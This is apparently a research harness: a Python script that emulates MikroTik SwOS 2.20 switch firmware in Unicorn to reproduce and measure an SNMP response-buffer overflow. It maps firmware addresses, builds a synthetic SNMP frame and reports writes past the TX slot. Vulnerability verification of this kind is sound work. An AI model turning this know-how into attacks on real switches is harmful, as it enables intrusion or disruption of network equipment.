#!/usr/bin/env python3
"""Minimal Unicorn harness for the SwOS 2.20 SNMP TX-buffer overflow.

Requires `unicorn` (`python3 -m pip install -r tools/requirements-dev.txt`).
Set `SWOS_IMAGE` to the firmware path if it is not the repo-root
`swos-css326-2.20.bin`.

The harness does not boot the switch OS. It seeds the minimal RAM state and a
synthetic RX frame, calls the network dispatcher at 0x40024c70, and records
writes past the 0x600-byte TX slot. This reproduces the response-building
overflow without modelling the switch ASIC.
"""
import argparse
import importlib.util
import os
import struct
import sys
from pathlib import Path

try:
    from unicorn import (
        UC_ARCH_ARM,
        UC_HOOK_CODE,
        UC_HOOK_MEM_READ_UNMAPPED,
        UC_HOOK_MEM_WRITE,
        UC_HOOK_MEM_WRITE_UNMAPPED,
        UC_MODE_THUMB,
        UC_PROT_ALL,
        Uc,
        UcError,
    )
    from unicorn.arm_const import (
        UC_ARM_REG_LR,
        UC_ARM_REG_PC,
        UC_ARM_REG_R0,
        UC_ARM_REG_R1,
        UC_ARM_REG_R6,
        UC_ARM_REG_R7,
        UC_ARM_REG_R8,
        UC_ARM_REG_SP,
    )
except ImportError:
    sys.exit("missing unicorn; run: python3 -m pip install -r tools/requirements-dev.txt")

ROOT = Path(__file__).resolve().parents[2]
IMAGE = Path(os.environ.get("SWOS_IMAGE", ROOT / "swos-css326-2.20.bin"))
POC = ROOT / "artifacts" / "snmp_overflow_getrequest.bin"

FLASH_BASE = 0x40020000
FLASH_SIZE = 0x12000
RAM_BASE = 0x40058000
RAM_SIZE = 0x28000
SENTINEL = 0x40000000

SETTINGS = 0x4005A370
SYS = 0x40058000
NET = 0x40059278
RX_RING = 0x40066420
TX_RING = 0x400664A0
RX_POOL = 0x4005E900
TX_POOL = 0x40061900
SNMP_COMMUNITY = 0x4005AE2F
CONSOLE_RING = 0x40064900
DISPATCHER = 0x40024C70
SLOT_SIZE = 0x600

MARKS = {
    0x40024DCE: "drop/exit",
    0x4002505C: "eth2-dispatch",
    0x40025070: "vlan-check",
    0x400253B4: "udp",
    0x40026480: "ipv4",
    0x40025A4C: "snmp-entry",
    0x40025A5A: "snmp-enable-check",
    0x40025AA4: "snmp-community-len",
    0x40025B0E: "snmp-pdu-tag",
    0x40025B20: "snmp-getrequest",
    0x40025CC8: "snmp-varbind-setup",
    0x40025D1A: "snmp-varbind-loop",
    0x40025D4C: "snmp-used-check",
    0x40025D56: "snmp-used-ok",
    0x40025DB2: "snmp-match-start",
    0x40025E0E: "snmp-next-entry",
    0x400261E6: "snmp-unknown-copy",
    0x40026208: "snmp-varbind-finalize",
    0x4002624E: "snmp-finalize",
    0x40025D7C: "snmp-write-lengths",
    0x40021344: "send",
    0x4002119C: "queue-tx",
}


def p16(value: int) -> bytes:
    return struct.pack(">H", value)


def checksum(data: bytes) -> int:
    if len(data) & 1:
        data += b"\0"
    total = sum(struct.unpack(f">{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def build_frame(
    snmp_payload: bytes,
    dst_mac: bytes,
    src_mac: bytes,
    src_ip: int,
    dst_ip: int,
    tag: bytes,
) -> tuple[bytes, int]:
    udp = p16(40000) + p16(161) + p16(8 + len(snmp_payload)) + b"\0\0" + snmp_payload
    ip_len = 20 + len(udp)
    ip = struct.pack(">BBHHHBBHII", 0x45, 0, ip_len, 0x1234, 0x4000, 64, 17, 0, src_ip, dst_ip)
    ip = ip[:10] + p16(checksum(ip)) + ip[12:]
    body = tag + p16(0x0800) + ip + udp
    frame = dst_mac + src_mac + body
    # Descriptor length includes the 8-byte tag inserted after the MAC and a 4-byte FCS.
    desc_len = len(frame) + 4
    return frame, desc_len


def setup_emulator(uc: Uc, verbose: bool = False):
    fw = IMAGE.read_bytes()
    uc.mem_map(FLASH_BASE, FLASH_SIZE, UC_PROT_ALL)
    uc.mem_write(FLASH_BASE, fw)
    uc.mem_map(RAM_BASE, RAM_SIZE, UC_PROT_ALL)
    uc.mem_map(SENTINEL, 0x1000, UC_PROT_ALL)
    uc.mem_write(SENTINEL, b"\x00\xbf\x00\xbf")

    def write32(addr: int, value: int) -> None:
        uc.mem_write(addr, struct.pack("<I", value))

    def write16(addr: int, value: int) -> None:
        uc.mem_write(addr, struct.pack("<H", value))

    # settings and SNMP defaults from main init
    uc.mem_write(SETTINGS + 0xABE, b"\x01")
    uc.mem_write(SNMP_COMMUNITY, b"public\0")
    write32(SETTINGS + 0xD4, 0xFFFFFFFF)        # port mask used by 0x40023850
    write32(SETTINGS + 0xAA8, RX_RING)          # RX descriptor ring
    uc.mem_write(SETTINGS + 0xAA0, b"\x00")     # RX slot 0

    # sys.b: CPU IP, device MAC, VLAN setting, board/version/name strings
    write32(SYS + 0x04, 0x010200C0)             # local IP 192.0.2.1 in packet byte order
    uc.mem_write(SYS + 0x08, bytes.fromhex("020000000001"))
    write16(SYS + 0xA2, 1)                      # avln: matches tag VLAN below
    uc.mem_write(SYS + 0xA0, b"\x00")           # no netmask filter
    uc.mem_write(SYS + 0x2E, b"CSS326-24G-2S+\0")
    uc.mem_write(SYS + 0x5E, b"MikroTik\0")
    uc.mem_write(SYS + 0x6E, b"2.20\0")

    # net state, TX slot index, port mask
    write32(NET + 0x5EC, TX_RING)
    write32(NET + 0x5E8, 0)
    write32(NET + 0x218, 0xFFFFFFFF)

    for slot in range(8):
        tx_desc = TX_RING + slot * 0x10
        write32(tx_desc + 0, 0)
        write32(tx_desc + 4, 0)
        write32(tx_desc + 8, TX_POOL + slot * SLOT_SIZE)
        write32(tx_desc + 0xC, TX_RING + ((slot + 1) & 7) * 0x10)
        rx_desc = RX_RING + slot * 0x10
        write32(rx_desc + 0, 0x80000000)
        write32(rx_desc + 4, 0x600)
        write32(rx_desc + 8, RX_POOL + slot * SLOT_SIZE)
        write32(rx_desc + 0xC, RX_RING + ((slot + 1) & 7) * 0x10)

    mapped = set()

    def map_page(addr: int) -> None:
        page = addr & ~0xFFF
        if page in mapped or RAM_BASE <= page < RAM_BASE + RAM_SIZE or page == SENTINEL:
            return
        try:
            uc.mem_map(page, 0x1000, UC_PROT_ALL)
            mapped.add(page)
            if verbose and len(mapped) < 20:
                print(f"  mapped MMIO page {page:#x}")
        except UcError:
            pass

    def unmapped(uc_, access, address, size, value, user):
        map_page(address)
        return True

    uc.hook_add(UC_HOOK_MEM_READ_UNMAPPED | UC_HOOK_MEM_WRITE_UNMAPPED, unmapped)
    return write32


def emulate(snmp_payload: bytes, slot: int = 0, verbose: bool = False, queued_next: bool = False) -> dict:
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    write32 = setup_emulator(uc, verbose)
    write32(NET + 0x5E8, slot)

    dst_mac = bytes.fromhex("020000000001")
    src_mac = bytes.fromhex("020000000002")
    src_ip = 0xC0000202
    dst_ip = 0xC0000201
    # RX tag: byte0 bit5 is the local/CPU flag, bytes2..3 are VLAN 1 (matches avln).
    tag = bytes.fromhex("2000000100000000")
    frame, desc_len = build_frame(snmp_payload, dst_mac, src_mac, src_ip, dst_ip, tag)
    uc.mem_write(RX_POOL, frame)
    write32(RX_RING + 0, 0x0C000000)
    write32(RX_RING + 4, desc_len << 16)

    target_base = TX_POOL + (slot + 1) * SLOT_SIZE if slot < 7 else CONSOLE_RING
    probe_len = 0x200
    if queued_next and slot < 7:
        # Pretend the next slot already holds a queued packet and its descriptor is busy.
        uc.mem_write(target_base, b"\x01" * SLOT_SIZE)
        write32(TX_RING + (slot + 1) * 0x10, 0x80301000)
        write32(TX_RING + (slot + 1) * 0x10 + 4, 0x600 << 16)
    target_before = bytes(uc.mem_read(target_base, probe_len))

    result_ptr = RAM_BASE + 0x1000
    write32(result_ptr, 0xDEADBEEF)
    uc.reg_write(UC_ARM_REG_SP, 0x4007FF00)
    uc.reg_write(UC_ARM_REG_LR, SENTINEL | 1)
    uc.reg_write(UC_ARM_REG_R0, result_ptr)
    pc = DISPATCHER | 1

    hits = []
    observed_slot = [None]
    send_len = [None]

    def hook_code(uc_, address, size, user):
        if address == SENTINEL:
            uc_.emu_stop()
            return
        if verbose and address in MARKS:
            regs = f"r1={uc_.reg_read(UC_ARM_REG_R1):#x} r6={uc_.reg_read(UC_ARM_REG_R6):#x}"
            if address in (0x400253B4, 0x40026480, 0x40025A4C):
                regs += (
                    f" r7={uc_.reg_read(UC_ARM_REG_R7):#x}"
                    f" r8={uc_.reg_read(UC_ARM_REG_R8):#x}"
                    f" r0={uc_.reg_read(UC_ARM_REG_R0):#x}"
                )
            print(f"  pc {address:#x}: {MARKS[address]} {regs}")
        if address == 0x40025A4C:
            hits.append("snmp")
            observed_slot[0] = struct.unpack("<I", uc_.mem_read(NET + 0x5E8, 4))[0]
        if address == 0x40021344:
            hits.append("send")
            send_len[0] = uc_.reg_read(UC_ARM_REG_R1)
            if verbose:
                print(f"  send: r1(payload_len)={send_len[0]:#x}")

    pool_writes = []

    def hook_write(uc_, access, address, size, value, user):
        if TX_POOL <= address < TX_POOL + 8 * SLOT_SIZE + 0x200:
            pool_writes.append((address, size, value))

    uc.hook_add(UC_HOOK_CODE, hook_code)
    uc.hook_add(UC_HOOK_MEM_WRITE, hook_write)

    err = None
    try:
        uc.emu_start(pc, SENTINEL, count=5_000_000)
    except UcError as exc:
        err = str(exc)

    pc_end = uc.reg_read(UC_ARM_REG_PC)
    result_value = struct.unpack("<I", uc.mem_read(result_ptr, 4))[0] & 0xFFFFFFFF
    ok = pc_end in (SENTINEL, SENTINEL | 1) and err is None
    active_slot = observed_slot[0] if observed_slot[0] is not None else slot
    slot_end = TX_POOL + (active_slot + 1) * SLOT_SIZE
    overflow = [(a, s, v) for a, s, v in pool_writes if a >= slot_end]
    tx_desc_word0 = struct.unpack("<I", uc.mem_read(TX_RING + active_slot * 0x10, 4))[0]
    tx_desc_word4 = struct.unpack("<I", uc.mem_read(TX_RING + active_slot * 0x10 + 4, 4))[0]
    tx_desc_len = tx_desc_word4 >> 16
    target_after = bytes(uc.mem_read(target_base, probe_len))
    changed = [i for i, (a, b) in enumerate(zip(target_before, target_after, strict=True)) if a != b]
    out = {
        "ok": ok,
        "pc": pc_end,
        "result": result_value,
        "error": err,
        "hits": hits,
        "tx_slot": active_slot,
        "send_len": send_len[0],
        "tx_desc_word0": tx_desc_word0,
        "tx_desc_len": tx_desc_len,
        "dma_overread": tx_desc_len - SLOT_SIZE if tx_desc_len else None,
        "pool_writes": len(pool_writes),
        "overflow_count": len(overflow),
        "overflow_lo": None,
        "overflow_hi": None,
        "overflow_first": overflow[:8],
        "overflow_last": overflow[-8:],
        "slot_end": slot_end,
        "target_base": target_base,
        "target_changed_lo": min(changed) if changed else None,
        "target_changed_hi": max(changed) + 1 if changed else None,
        "target_changed_count": len(changed),
    }
    if overflow:
        out["overflow_lo"] = min(a for a, _, _ in overflow)
        out["overflow_hi"] = max(a + s for a, s, _ in overflow)
    return out


def load_default_payload() -> bytes:
    if POC.exists():
        return POC.read_bytes()
    tool = ROOT / "tools" / "re" / "snmp_overflow_poc.py"
    spec = importlib.util.spec_from_file_location("snmp_overflow_poc", tool)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    payload, _ = module.build_request()
    return payload


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--payload", type=Path, help="SNMP request payload file")
    parser.add_argument("--slot", type=int, default=0, choices=range(8), help="initial TX slot (default: 0)")
    parser.add_argument("-v", "--verbose", action="store_true")
    parser.add_argument("--queued-next", action="store_true", help="pre-fill and mark the next TX slot busy")
    args = parser.parse_args()

    if not IMAGE.exists():
        sys.exit(f"firmware image not found: {IMAGE} (set SWOS_IMAGE)")
    payload = args.payload.read_bytes() if args.payload else load_default_payload()
    result = emulate(payload, slot=args.slot, verbose=args.verbose, queued_next=args.queued_next)
    state = "ok" if result["ok"] else "stopped"
    print(
        f"dispatcher: {state} pc={result['pc']:#x} result={result['result']:#x} "
        f"hits={result['hits']} slot={result['tx_slot']}"
    )
    if result["error"]:
        print(f"error: {result['error']}")
    if result["send_len"] is not None:
        print(f"send payload length: {result['send_len']} bytes")
    if result["tx_desc_len"]:
        print(
            f"TX descriptor: frame length {result['tx_desc_len']} bytes, "
            f"slot {SLOT_SIZE} bytes, over-read {result['dma_overread']} bytes"
        )
    if result["overflow_count"]:
        lo, hi = result["overflow_lo"], result["overflow_hi"]
        print(
            f"overflow writes: {result['overflow_count']} accesses, "
            f"range {lo:#x}..{hi:#x} ({hi - lo} bytes)"
        )
        for address, size, value in result["overflow_first"]:
            print(f"  write {address:#x} size={size} value={value:#x}")
        if lo >= CONSOLE_RING:
            print(f"slot 7 reaches console ring at {CONSOLE_RING:#x}")
        elif result["target_changed_count"]:
            print(
                f"next TX slot target {result['target_base']:#x}: "
                f"offsets {result['target_changed_lo']:#x}..{result['target_changed_hi'] - 1:#x} "
                f"({result['target_changed_count']} bytes changed)"
            )
        if args.queued_next:
            print("next TX slot was pre-filled as queued and marked busy")
    else:
        print("no overflow write observed")
    return 0 if result["ok"] and result["overflow_count"] else 1


if __name__ == "__main__":
    sys.exit(main())
